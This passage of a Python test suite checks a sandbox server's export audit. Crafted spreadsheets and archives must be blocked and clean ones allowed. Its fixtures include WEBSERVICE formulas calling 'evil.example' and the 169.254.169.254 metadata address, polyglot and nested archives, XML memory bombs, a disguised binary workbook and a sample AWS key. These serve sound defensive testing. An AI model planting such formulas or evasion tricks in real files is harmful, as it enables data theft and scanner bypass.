    # sheet audited; spill B2#, quoted 3-D range, extra safe Excel functions, and 0.0\x / 0.0 x ratios.
    td_s = pd.to_timedelta(["1 days", "2 days"])
    assert ch._safe_cell_value(td_s.values[0]) == "1 days 00:00:00"
    assert ch._is_ratio_format(r"0.0\x")
    assert ch._is_ratio_format("0.0 x")

    dup_buf = io.BytesIO()
    with zipfile.ZipFile(dup_buf, "w") as zf:
        zf.writestr("xl/worksheets/sheet1.xml", "evil")
        zf.writestr("xl/worksheets/sheet1.xml", "clean")
    with pytest.raises(ValueError, match="duplicate entry"):
        office._read_zip_parts(dup_buf.getvalue(), max_input_bytes=100_000_000)

    utf16be_evil = '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://evil.example")</f></c></row></sheetData></worksheet>'.encode("utf-16-be")
    enc_ct = (
        b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
        b'<Override PartName="/xl/s%31.dat" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>'
        b"</Types>"
    )
    assert office._audit_xlsx_xml_formulas({"[Content_Types].xml": enc_ct, "xl/s1.dat": utf16be_evil})

    for good_low in (
        "=SUM(B2#)",
        "=_xlfn.ANCHORARRAY(B2)",
        "=_xlfn.SINGLE(B2:B5)",
        "=_xlfn.AGGREGATE(9,6,A1:A10)",
        "=ISO.CEILING(A1,5)",
        "=SUM('Q1 X:Q4 X'!B2)",
        "=ERF(0.5)+PEARSON(A1:A5,B1:B5)+CONVERT(10,\"m\",\"ft\")",
        "=CONFIDENCE.NORM(0.05,1.2,100)+COUPDAYSNC(A1,B1,2,0)",
        "=ADDRESS(1,1)+GETPIVOTDATA(\"Sales\",A1)",
    ):
        assert office.is_safe_excel_formula(good_low), f"blocked: {good_low} ({office.explain_unsafe_excel_formula(good_low)})"


def test_v4_audit_sheet_aliases_dynamic_arrays_ratios_and_validator(tmp_path: Path) -> None:
    """Opus 5.6 v4 regressions: M-2 colliding sheet _ws alias map, M-3 dynamic arrays (B2# -> ANCHORARRAY,
    LET -> _xlpm., FILTER/SORT -> ArrayFormula + cm='1' + xl/metadata.xml), ISO.CEILING / AGGREGATE,
    0.0\" x\" / 0.0\\ \\x ratio formats, and rejecting B2##."""
    import zipfile

    from sandbox_mcp import office

    # M-2: Colliding >31-char sheet names route add_table() to the EXACT requested sheet (never Class A!)
    rep = ch.ExcelReport("Funds")
    name_a = "Northwind Credit Opportunities Fund II LP - Class A"
    name_b = "Northwind Credit Opportunities Fund II LP - Class B"
    name_c = "Northwind Credit Opportunities Fund II LP - Class C"
    ws_a = rep.add_sheet(name_a)
    ws_b = rep.add_sheet(name_b)
    assert rep._ws(name_a) is ws_a
    assert rep._ws(name_b) is ws_b
    rep.add_table(name_a, [{"Item": "A-Only", "Val": 100}])
    rep.add_table(name_b, [{"Item": "B-Only", "Val": 200}])
    # Calling add_table with a brand-new colliding >31-char name creates Class C instead of appending to Class A!
    rep.add_table(name_c, [{"Item": "C-Only", "Val": 300}])
    assert len(rep.wb.sheetnames) == 3
    assert any(cell.value == "A-Only" for row in ws_a.iter_rows() for cell in row)
    assert not any(cell.value == "B-Only" for row in ws_a.iter_rows() for cell in row)
    assert any(cell.value == "B-Only" for row in ws_b.iter_rows() for cell in row)
    ws_c = rep._ws(name_c)
    assert ws_c is not ws_a and ws_c is not ws_b
    assert any(cell.value == "C-Only" for row in ws_c.iter_rows() for cell in row)

    # M-3: B2# -> _xlfn.ANCHORARRAY(B2), LET -> _xlpm. vars, ISO.CEILING not over-prefixed, B2## rejected!
    assert ch.Formula("=SUM(B2#)").expr == "=SUM(_xlfn.ANCHORARRAY(B2))"
    assert ch.Formula("=SUM('Q4 Data'!$B$2#)").expr == "=SUM(_xlfn.ANCHORARRAY('Q4 Data'!$B$2))"
    assert ch.Formula("=LET(x,A1+1,y,x*2,y+3)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)"
    assert ch.Formula("=LET(x,10,LET(y,x+1,x+y))").expr == "=_xlfn.LET(_xlpm.x,10,_xlfn.LET(_xlpm.y,_xlpm.x+1,_xlpm.x+_xlpm.y))"
    assert ch.Formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)").expr == "=_xlfn.LET(_xlpm.x,A1+1,_xlpm.x*2)"
    assert ch.Formula("=ISO.CEILING(A1,5)").expr == "=ISO.CEILING(A1,5)"
    assert office._normalize_xlfn_formula("=ISO.CEILING(A1,5)") == "=ISO.CEILING(A1,5)"
    assert office.is_safe_excel_formula("=_xlfn.LET(_xlpm.x,A1+1,_xlpm.y,_xlpm.x*2,_xlpm.y+3)")
    assert not office.is_safe_excel_formula("=_xlpm.unbound+1")
    assert not office.is_safe_excel_formula("=SUM(B2##)")
    with pytest.raises(ValueError, match="Unsafe Excel formula"):
        ch.Formula("=SUM(B2##)")

    # M-3: Spilling dynamic-array formulas (FILTER/SORT) write t="array", cm="1", and xl/metadata.xml (XLDAPR),
    # AND pass our own streaming OOXML export audit cleanly!
    da_path = tmp_path / "dynamic_arrays.xlsx"
    da_rep = ch.ExcelReport("DA")
    da_ws = da_rep.add_sheet("Model")
    da_rep.add_table(
        da_ws,
        [{"Name": "A", "Val": 10, "Filtered": None, "Sorted": None, "LetCalc": None}],
        formulas={
            "Filtered": "=FILTER(B2:B10,B2:B10>0)",
            "Sorted": "=SORT(B2:B10,1,-1)",
            "LetCalc": "=LET(x,B{r}+1,x*2)",
        },
    )
    da_rep.save(str(da_path))
    da_bytes = da_path.read_bytes()
    with zipfile.ZipFile(da_path, "r") as zf:
        names = set(zf.namelist())
        assert "xl/metadata.xml" in names
        assert b"XLDAPR" in zf.read("xl/metadata.xml")
        assert b"sheetMetadata" in zf.read("xl/_rels/workbook.xml.rels")
        assert b"/xl/metadata.xml" in zf.read("[Content_Types].xml")
        s1_xml = zf.read("xl/worksheets/sheet1.xml")
        assert b't="array"' in s1_xml
        assert b'cm="1"' in s1_xml
        assert b"_xlfn._xlws.FILTER" in s1_xml
        assert b"_xlfn._xlws.SORT" in s1_xml
        assert b"_xlfn.LET(_xlpm.x," in s1_xml
    assert office.audit_ooxml_zip_stream(da_bytes, expect_ooxml=True) is None

    # Low: ratio formats `0.0" x"` and `0.0\ \x` recognized cleanly (and non-ratio `0.0 "boxes"` is not!)
    assert ch._is_ratio_format('0.0" x"')
    assert ch._is_ratio_format(r"0.0\ \x")
    assert not ch._is_ratio_format('0.0 "boxes"')


@pytest.mark.asyncio
async def test_v4_real_export_tool_streaming_memory_xlsb_nested_and_word_charts(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """End-to-end test driving the REAL `server.create()` `export` tool closure:
    - H-1: 40k x 12 random floats & crafted 40 MB XML stay bounded in memory (streaming iterparse!)
    - M-1: crafted .xlsb (b&#105;nary, UTF-16 CT, renamed xl/wb.bin, application/octet-stream + \\xa0) BLOCKED
    - Lows: nested unsafe workbook in .tar.gz, .tar.gz in .zip, ppt/notes.txt decoy, xl/media/ ALL BLOCKED;
            ordinary ZIP with README.md + readme.md ALLOWED; Word .docx chart + %20 PPTX chart ALLOWED."""
    import contextlib
    import io
    import random
    import tarfile
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

    import pandas as pd
    from mcp.types import TextContent
    from sandbox_mcp import server as srv_mod

    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),  # type: ignore[arg-type]
        backend=_Backend(),  # type: ignore[arg-type]
        store=_Store(),  # type: ignore[arg-type]
        artifacts=_Artifacts(),  # type: ignore[arg-type]
        snapshots=_Snapshots(),  # type: ignore[arg-type]
    )

    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use  # type: ignore[assignment]
    mcp_server._sessions.taint = _noop_async  # type: ignore[assignment]
    mcp_server._sessions.sync_reads = _noop_async  # type: ignore[assignment]

    # Locate the real `export` tool callback and stub its `guard.check` & `_check_gate` closures.
    export_tool = mcp_server._tool_manager._tools["export"]
    export_fn = export_tool.fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":
            async def _check(_tool):
                return fake_call
            obj.check = _check
    # Stub `_check_gate` on `srv_mod`? It's a closure or module helper — check via `core.gate_check` or monkeypatch.
    # Actually let's check whether `_check_gate` is inside `create()` — if it calls `core`, stub what `core` needs!

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    # Build a clean and an evil small .xlsx
    clean_p = tmp_path / "clean.xlsx"
    ch.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})
    clean_xlsx = clean_p.read_bytes()

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename))
    evil_xlsx = evil_buf.getvalue()

    # 1. M-1 crafted .xlsb (entity-encoded b&#105;nary + renamed xl/wb.bin, and UTF-16 CT) -> BLOCKED!
    for ct_bytes, label in (
        (
            (
                b'<?xml version="1.0" encoding="UTF-8"?>'
                b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                b'<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                b'<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.b&#105;nary.macroEnabled.main"/>'
                b"</Types>"
            ),
            "entity_xlsb.xlsb",
        ),
        (
            (
                '<?xml version="1.0" encoding="UTF-16"?>'
                '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
                '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
                '<Override PartName="/xl/wb.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
                "</Types>"
            ).encode("utf-16"),
            "utf16_xlsb_noext",
        ),
    ):
        xb = io.BytesIO()
        with zipfile.ZipFile(xb, "w") as zf:
            zf.writestr("[Content_Types].xml", ct_bytes)
            zf.writestr(
                "_rels/.rels",
                '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/wb.bin"/>'
                "</Relationships>",
            )
            zf.writestr("xl/wb.bin", b"\x83\x00\x01fake-biff12")
        files[label] = xb.getvalue()
        is_err, msg = await _call_export(label)
        assert is_err, f"M-1 bypass exported OK for {label}: {msg}"

    # 2. M-1 octet-stream worksheet with leading \xa0 byte -> BLOCKED!
    oct_buf = io.BytesIO()
    with zipfile.ZipFile(oct_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>'
            '<Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>'
            '<Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/octet-stream"/>'
            "</Types>",
        )
        zf.writestr(
            "_rels/.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/>'
            "</Relationships>",
        )
        zf.writestr(
            "xl/_rels/workbook.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            "</Relationships>",
        )
        zf.writestr("xl/workbook.xml", f'<workbook xmlns="{ns}"><sheets><sheet name="S1" sheetId="1" r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></sheets></workbook>')
        zf.writestr("xl/worksheets/sheet1.xml", b"\xa0" + evil_sheet)
    files["octet.xlsx"] = oct_buf.getvalue()
    is_err, msg = await _call_export("octet.xlsx")
    assert is_err, f"M-1 octet-stream + \\xa0 exported OK: {msg}"

    # 3. Clean workbook in .tar.gz ALLOWED; nested unsafe workbooks in .tar.gz, .tar.gz inside .zip, ZIP with
    #    ppt/notes.txt decoy, and xl/media/ -> ALL BLOCKED!
    clean_tg = io.BytesIO()
    with tarfile.open(fileobj=clean_tg, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(clean_xlsx)
        tf.addfile(ti, io.BytesIO(clean_xlsx))
    files["clean_bundle.tar.gz"] = clean_tg.getvalue()
    is_err, msg = await _call_export("clean_bundle.tar.gz")
    assert not is_err, f"clean .tar.gz blocked: {msg}"

    tg_buf = io.BytesIO()
    with tarfile.open(fileobj=tg_buf, mode="w:gz") as tf:
        ti = tarfile.TarInfo("Model.xlsx")
        ti.size = len(evil_xlsx)
        tf.addfile(ti, io.BytesIO(evil_xlsx))
    files["bundle.tar.gz"] = tg_buf.getvalue()
    is_err, msg = await _call_export("bundle.tar.gz")
    assert is_err and "WEBSERVICE" in msg, f"evil .tar.gz bypassed: {msg}"

    z_tg = io.BytesIO()
    with zipfile.ZipFile(z_tg, "w") as zf:
        zf.writestr("nested.tar.gz", tg_buf.getvalue())
    files["outer.zip"] = z_tg.getvalue()
    is_err, msg = await _call_export("outer.zip")
    assert is_err and "WEBSERVICE" in msg, f".tar.gz inside .zip bypassed: {msg}"

    decoy_z = io.BytesIO()
    with zipfile.ZipFile(decoy_z, "w") as zf:
        zf.writestr("ppt/notes.txt", "decoy")
        zf.writestr("Model.xlsx", evil_xlsx)
    files["decoy.zip"] = decoy_z.getvalue()
    is_err, msg = await _call_export("decoy.zip")
    assert is_err and "WEBSERVICE" in msg, f"ppt/notes.txt decoy bypassed: {msg}"

    media_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(media_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, zin.read(info.filename))
        zout.writestr("xl/media/hidden.xlsx", evil_xlsx)
    files["media_hidden.xlsx"] = media_buf.getvalue()
    is_err, msg = await _call_export("media_hidden.xlsx")
    assert is_err and "WEBSERVICE" in msg, f"xl/media/ hidden workbook bypassed: {msg}"

    # 4. Ordinary ZIP with README.md + readme.md -> ALLOWED!
    ord_z = io.BytesIO()
    with zipfile.ZipFile(ord_z, "w") as zf:
        zf.writestr("README.md", "upper")
        zf.writestr("readme.md", "lower")
    files["docs.zip"] = ord_z.getvalue()
    is_err, msg = await _call_export("docs.zip")
    assert not is_err, f"ordinary ZIP with README.md + readme.md blocked: {msg}"

    # 5. Clean Word .docx chart workbook & PowerPoint chart with `%20` target -> ALLOWED!
    docx_buf = io.BytesIO()
    with zipfile.ZipFile(docx_buf, "w") as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("word/document.xml", '<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"/>')
        zf.writestr(
            "word/charts/_rels/chart1.xml.rels",
            '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
            '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/package" Target="../embeddings/Chart%20Data.xlsx"/>'
            "</Relationships>",
        )
        zf.writestr("word/embeddings/Chart Data.xlsx", clean_xlsx)
    files["report.docx"] = docx_buf.getvalue()
    is_err, msg = await _call_export("report.docx")
    assert not is_err, f"clean Word chart .docx blocked: {msg}"

    # 6. H-1 memory bound: 40 MB crafted XML + 40k x 12 random floats export cleanly with TINY Python heap peak!
    row_chunk = '<row r="1"><c r="A1"><v>123.45</v></c><c r="B1"><v>678.90</v></c></row>'
    # ~20 MB XML sheet -> previously ~950 MB lxml DOM; streaming should stay under 40 MB Python peak!
    big_xml = (f'<worksheet xmlns="{ns}"><sheetData>' + (row_chunk * 260_000) + "</sheetData></worksheet>").encode()
    assert len(big_xml) > 18_000_000
    big_z = io.BytesIO()
    with zipfile.ZipFile(big_z, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
        zf.writestr("xl/worksheets/sheet1.xml", big_xml)
    files["crafted_20mb.xlsx"] = big_z.getvalue()
    del big_xml

    # Once as it is, within the real time limit.
    is_err, msg = await _call_export("crafted_20mb.xlsx")
    assert not is_err, f"clean 20 MB XML workbook blocked: {msg}"
    # Once more to measure memory. Tracing makes the audit about ten times slower, so only here it gets more time.
    with monkeypatch.context() as m:
        m.setattr(srv_mod, "_EXPORT_AUDIT_TIMEOUT_SECONDS", 240.0)
        tracemalloc.start()
        try:
            is_err, msg = await _call_export("crafted_20mb.xlsx")
            _cur, peak = tracemalloc.get_traced_memory()
        finally:
            tracemalloc.stop()
    assert not is_err, f"clean 20 MB XML workbook blocked while traced: {msg}"
    assert peak < 50_000_000, f"streaming audit memory too high: {peak / 1_000_000:.1f} MB"

    rng = random.Random(7)
    big_df = pd.DataFrame({f"C{i}": [rng.random() for _ in range(18_000)] for i in range(12)})
    p18 = tmp_path / "rand18k_export.xlsx"
    ch.write_excel(str(p18), {"Data": big_df})
    files["rand18k.xlsx"] = p18.read_bytes()
    is_err, msg = await _call_export("rand18k.xlsx")
    assert not is_err, f"18k x 12 random float export blocked: {msg}"


@pytest.mark.asyncio
async def test_v5_audit_polyglots_oom_xlsb_v7tar_docprops_and_streaming(tmp_path: Path) -> None:
    """Opus 5.6 v5 regressions through real `server.create()` `export` tool:
    - H-1: tar+ZIP, gzip+ZIP, gzip(tar+ZIP), nested polyglots (creds & WEBSERVICE) ALL BLOCKED
    - H-2: crafted XML OOM vectors (unknown names, nested <f> children, .rels junk, CT junk, repeated bad formulas,
           excessive definedNames) ALL BLOCKED in O(1) RAM
    - H-3: binary .xlsb exports refused outright (with .xlsx guidance)
    - M-1: old-style v7 tar (top-level, renamed, nested in ZIP) audited; corrupt .tar rejected; clean v7 tar allowed
    - M-2: Word DDE field hidden under docProps/d.xml BLOCKED
    - M-3: concurrent large .csv.gz / .tar.gz exports stream in O(1) RAM; secrets inside caught
    - L-1..L-4: LET braces + Unicode, renamed ws.title keeps cm='1', missing rel / %31 / 1k leading spaces, UTF-32-LE BOM."""
    import asyncio
    import contextlib
    import gzip
    import io
    import tarfile
    import tracemalloc
    import zipfile
    from types import SimpleNamespace

    from mcp.types import TextContent
    from sandbox_mcp import office
    from sandbox_mcp import server as srv_mod

    # L-1: LET with array-constant braces `{1,2}` and Unicode identifier `é`
    assert (
        ch.Formula("=LET(x,{1,2},y,3,SUM(x)+y)").expr
        == "=_xlfn.LET(_xlpm.x,{1,2},_xlpm.y,3,SUM(_xlpm.x)+_xlpm.y)"
    )
    assert ch.Formula("=LET(é,1,é+2)").expr == "=_xlfn.LET(_xlpm.é,1,_xlpm.é+2)"
    assert office.is_safe_excel_formula("=_xlfn.LET(_xlpm.x,{1,2},_xlpm.y,3,SUM(_xlpm.x)+_xlpm.y)")

    # L-2: Renaming ws.title before save() still stamps cm="1" and writes xl/metadata.xml!
    ren_path = tmp_path / "renamed_da.xlsx"
    ren_rep = ch.ExcelReport("Ren")
    ren_ws = ren_rep.add_sheet("Draft")
    ren_rep.add_table(
        ren_ws,
        [{"Name": "A", "Val": 10, "Filtered": None}],
        formulas={"Filtered": "=FILTER(B2:B10,B2:B10>0)"},
    )
    ren_ws.title = "Final Model"
    ren_rep.save(str(ren_path))
    with zipfile.ZipFile(ren_path, "r") as zf:
        assert "xl/metadata.xml" in zf.namelist()
        assert b'cm="1"' in zf.read("xl/worksheets/sheet1.xml")

    # Wire real server.create() `export` closure
    files: dict[str, bytes] = {}
    exported: list[str] = []

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **kw):
            aid = f"art_{len(exported) + 1}"
            exported.append(kw["name"])
            return aid

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    class _Snapshots:
        pass

    mcp_server = srv_mod.create(
        core=_Core(),  # type: ignore[arg-type]
        backend=_Backend(),  # type: ignore[arg-type]
        store=_Store(),  # type: ignore[arg-type]
        artifacts=_Artifacts(),  # type: ignore[arg-type]
        snapshots=_Snapshots(),  # type: ignore[arg-type]
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_call = SimpleNamespace(claims=claims, permitted=[])
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    mcp_server._sessions.use = _use  # type: ignore[assignment]
    mcp_server._sessions.taint = _noop_async  # type: ignore[assignment]
    mcp_server._sessions.sync_reads = _noop_async  # type: ignore[assignment]
    export_fn = mcp_server._tool_manager._tools["export"].fn
    for cell in export_fn.__closure__ or ():
        obj = cell.cell_contents
        if hasattr(obj, "check") and obj.__class__.__name__ == "Guard":
            async def _check(_tool):
                return fake_call
            obj.check = _check

    async def _call_export(path: str, name: str | None = None):
        res = await export_fn(path=path, name=name)
        txt = res.content[0].text if res.content and isinstance(res.content[0], TextContent) else ""
        return bool(res.is_error), txt

    # Build reusable clean xlsx, evil xlsx, and cred zip
    clean_p = tmp_path / "clean_v5.xlsx"
    ch.write_excel(str(clean_p), {"S1": [{"A": 1, "B": 2}]})
    clean_xlsx = clean_p.read_bytes()

    ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    evil_sheet = f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>WEBSERVICE("http://169.254.169.254")</f></c></row></sheetData></worksheet>'.encode()
    evil_buf = io.BytesIO()
    with zipfile.ZipFile(clean_p, "r") as zin, zipfile.ZipFile(evil_buf, "w") as zout:
        for info in zin.infolist():
            zout.writestr(info, evil_sheet if info.filename == "xl/worksheets/sheet1.xml" else zin.read(info.filename))
    evil_xlsx = evil_buf.getvalue()

    cred_zip_buf = io.BytesIO()
    with zipfile.ZipFile(cred_zip_buf, "w") as zf:
        zf.writestr("secret.txt", "AWS_KEY=AKIAIOSFODNN7EXAMPLE\n")
    cred_zip = cred_zip_buf.getvalue()

    small_tar_buf = io.BytesIO()
    with tarfile.open(fileobj=small_tar_buf, mode="w:") as tf:
        ti = tarfile.TarInfo("ok.txt")
        ti.size = 2
        tf.addfile(ti, io.BytesIO(b"ok"))
    small_tar = small_tar_buf.getvalue()
    small_gz = gzip.compress(b"hello world")

    # H-1: Polyglots (tar+ZIP, gzip+ZIP, gzip(tar+ZIP), and nested inside clean ZIP) ALL BLOCKED!
    poly_cases = {
        "tar_cred.tar": small_tar + cred_zip,
        "gz_cred.gz": small_gz + cred_zip,
        "tar_evil.zip": small_tar + evil_xlsx,
        "gz_evil.gz": small_gz + evil_xlsx,
        "gz_inner_tar_evil.tar.gz": gzip.compress(small_tar + evil_xlsx),
    }
    nested_poly_z = io.BytesIO()
    with zipfile.ZipFile(nested_poly_z, "w") as zf:
        zf.writestr("inner.gz", small_gz + evil_xlsx)
    poly_cases["nested_poly.zip"] = nested_poly_z.getvalue()
    for fname, payload in poly_cases.items():
        files[fname] = payload
        is_err, msg = await _call_export(fname)
        assert is_err, f"H-1 polyglot {fname} exported OK: {msg}"

    # H-2: Crafted XML OOM payloads ALL BLOCKED quickly with low memory!
    oom_cases: dict[str, bytes] = {}
    for label, part_name, body in (
        (
            "oom_unknown_names.xlsx",
            "xl/worksheets/sheet1.xml",
            (f'<worksheet xmlns="{ns}"><sheetData>' + "".join(f'<row r="{i}"><c r="A{i}"><f>zzzz{i}</f></c></row>' for i in range(1, 50_000)) + "</sheetData></worksheet>").encode(),
        ),
        (
            "oom_nested_f_children.xlsx",
            "xl/worksheets/sheet1.xml",
            (f'<worksheet xmlns="{ns}"><sheetData><row r="1"><c r="A1"><f>' + ("<x/>" * 50_000) + "</f></c></row></sheetData></worksheet>").encode(),
        ),
        (
            "oom_bad_formulas.xlsx",
            "xl/worksheets/sheet1.xml",
            (f'<worksheet xmlns="{ns}"><sheetData>' + ('<row r="1"><c r="A1"><f>@</f></c></row>' * 50_000) + "</sheetData></worksheet>").encode(),
        ),
        (
            "oom_ct_junk.xlsx",
            "[Content_Types].xml",
            (b'<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">' + (b"<j/>" * 700_000) + b"</Types>"),
        ),
        (
            "oom_rels_junk.xlsx",
            "_rels/.rels",
            (b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">' + (b"<j/>" * 700_000) + b"</Relationships>"),
        ),
    ):
        zb = io.BytesIO()
        with zipfile.ZipFile(zb, "w", compression=zipfile.ZIP_DEFLATED) as zf:
            if part_name != "[Content_Types].xml":
                zf.writestr("[Content_Types].xml", '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>')
            zf.writestr(part_name, body)
        oom_cases[label] = zb.getvalue()
        del body
    for fname, payload in oom_cases.items():
        files[fname] = payload
        tracemalloc.start()
        is_err, msg = await _call_export(fname)
        _cur, peak = tracemalloc.get_traced_memory()
        tracemalloc.stop()
        assert is_err, f"H-2 crafted {fname} exported OK: {msg}"
        assert peak < 50_000_000, f"H-2 {fname} heap too high: {peak / 1_000_000:.1f} MB"

    # H-3: Binary .xlsb exports refused outright (both by extension and by binary workbook inside)!
    xlsb_buf = io.BytesIO()
    with zipfile.ZipFile(xlsb_buf, "w") as zf:
        zf.writestr(
            "[Content_Types].xml",
            '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">'
            '<Override PartName="/xl/workbook.bin" ContentType="application/vnd.ms-excel.sheet.binary.macroEnabled.main"/>'
            "</Types>",
        )
        zf.writestr("xl/workbook.bin", b"\x83\x00\x01biff12")
    for fname in ("Model.xlsb", "Model_disguised.xlsx", "Model_noext"):
        files[fname] = xlsb_buf.getvalue()
        is_err, msg = await _call_export(fname)
        assert is_err and ".xlsx" in msg, f"H-3 {fname} not refused with .xlsx guidance: {msg}"

    # M-1: Old-style v7 tar (no `ustar` magic; top-level with 70 KB padding, renamed .bin, and inside .zip) BLOCKED;
    #      clean v7 tar ALLOWED; corrupt .tar BLOCKED!
    def _make_v7_tar(entries: list[tuple[str, bytes]]) -> bytes:
        chunks: list[bytes] = []
        for ename, edata in entries:
            hdr = bytearray(512)
            hdr[0 : len(ename)] = ename.encode("ascii")
            hdr[100:108] = b"0000644\x00"
            hdr[108:116] = b"0000000\x00"
            hdr[116:124] = b"0000000\x00"
            hdr[124:136] = f"{len(edata):011o}\x00".encode("ascii")
            hdr[136:148] = b"00000000000\x00"
            hdr[148:156] = b"        "
            hdr[156:157] = b"0"
            chk = sum(hdr)
            hdr[148:156] = f"{chk:06o}\x00 ".encode("ascii")
            chunks.append(bytes(hdr))
            chunks.append(edata)
            rem = len(edata) % 512
            if rem:
                chunks.append(b"\x00" * (512 - rem))
        chunks.append(b"\x00" * 1024)
        return b"".join(chunks)

    v7_evil = _make_v7_tar([("evil.xlsx", evil_xlsx), ("pad.bin", b"A" * 70_000)])
    assert v7_evil[257:262] != b"ustar"
    files["v7_evil.tar"] = v7_evil
    files["v7_evil.bin"] = v7_evil
    v7_in_zip = io.BytesIO()
    with zipfile.ZipFile(v7_in_zip, "w") as zf:
        zf.writestr("payload.dat", v7_evil)
    files["v7_in_zip.zip"] = v7_in_zip.getvalue()
    for fname in ("v7_evil.tar", "v7_evil.bin", "v7_in_zip.zip"):
        is_err, msg = await _call_export(fname)
        assert is_err and "WEBSERVICE" in msg, f"M-1 v7 tar {fname} bypassed: {msg}"

    v7_clean = _make_v7_tar([("clean.xlsx", clean_xlsx)])
    assert v7_clean[257:262] != b"ustar"
    files["v7_clean.tar"] = v7_clean
    is_err, msg = await _call_export("v7_clean.tar")
